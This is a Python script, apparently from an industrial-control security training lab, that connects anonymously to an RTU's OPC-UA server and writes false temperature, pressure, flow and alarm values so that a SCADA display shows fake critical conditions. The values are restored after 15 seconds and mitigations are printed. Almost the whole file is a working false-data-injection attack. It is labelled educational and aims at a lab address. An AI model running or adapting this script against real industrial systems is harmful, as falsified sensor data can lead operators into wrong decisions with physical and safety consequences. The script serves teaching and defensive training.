#!/usr/bin/env python3
"""
Lab 4 — OPC-UA Anonymous Write Attack
Injects false sensor values into the RTU — no authentication needed.
The FUXA SCADA will display the false values as real data.

Run: python3 scripts/05_opcua_attack.py
"""
import os, sys, asyncio
from colorama import Fore, Style, init
init(autoreset=True)

try:
    from asyncua import Client, ua
except ImportError:
    print("[!] asyncua not installed")
    sys.exit(1)

RTU_IP  = os.getenv("RTU_IP", "192.168.10.30")
RTU_URL = f"opc.tcp://{RTU_IP}:4840/ot-lab/rtu/"


async def main():
    print(f"\n{Fore.RED}{'='*62}")
    print("  OPC-UA Anonymous Write Attack  —  EDUCATIONAL USE ONLY")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    async with Client(RTU_URL) as client:
        print(f"{Fore.GREEN}[+] Connected anonymously — no credentials{Style.RESET_ALL}")

        objects = await client.nodes.root.get_child(["0:Objects"])
        rtu     = await objects.get_child(["2:RTU-001"])

        async def get_node(name):
            return await rtu.get_child([f"2:{name}"])

        # Read originals
        temp_node   = await get_node("Temperature_TT101")
        pres_node   = await get_node("Pressure_PT201")
        flow_node   = await get_node("FlowRate_FT301")
        status_node = await get_node("Status_ST601")

        orig_temp   = await temp_node.read_value()
        orig_pres   = await pres_node.read_value()
        orig_flow   = await flow_node.read_value()

        print(f"\n  Original values:")
        print(f"    Temperature: {orig_temp:.2f} °C")
        print(f"    Pressure:    {orig_pres:.4f} bar")
        print(f"    Flow:        {orig_flow:.1f} L/min")

        print(f"\n{Fore.RED}  [*] Injecting false sensor data...{Style.RESET_ALL}")
        print("      Temperature → 55.0 °C   (critical over-temperature)")
        print("      Pressure    → 3.1 bar   (over-pressure)")
        print("      Flow        → 0.0 L/min (no flow — pump failure)")
        print("      Status      → 2 (ALARM)\n")

        await temp_node.write_value(55.0)
        await pres_node.write_value(3.1)
        await flow_node.write_value(0.0)
        await status_node.write_value(ua.Int32(2))

        # Verify
        print("  Verified in OPC-UA server:")
        print(f"    Temperature: {Fore.RED}{await temp_node.read_value():.1f} °C{Style.RESET_ALL}")
        print(f"    Pressure:    {Fore.RED}{await pres_node.read_value():.1f} bar{Style.RESET_ALL}")
        print(f"    Flow:        {Fore.RED}{await flow_node.read_value():.1f} L/min{Style.RESET_ALL}")
        print(f"    Status:      {Fore.RED}ALARM{Style.RESET_ALL}")

        print(f"\n  {Fore.GREEN}✓ Anonymous write succeeded{Style.RESET_ALL}")
        print(f"  Open FUXA SCADA (http://localhost:1881) — it now shows critical alarms")
        print(f"  Operators may make wrong decisions based on this false data.\n")
        print("  Holding for 15s then restoring...")

        await asyncio.sleep(15)

        await temp_node.write_value(orig_temp)
        await pres_node.write_value(orig_pres)
        await flow_node.write_value(orig_flow)
        await status_node.write_value(ua.Int32(0))
        print(f"  {Fore.GREEN}Restored original values{Style.RESET_ALL}")

        print(f"\n  Mitigations:")
        print("    • Enable OPC-UA security (sign + encrypt, require certificates)")
        print("    • Disable anonymous access in server config")
        print("    • Network firewall — only SCADA server should reach OPC-UA port")
        print("    • Read-only tags for sensors (no client writes)\n")


if __name__ == "__main__":
    asyncio.run(main())
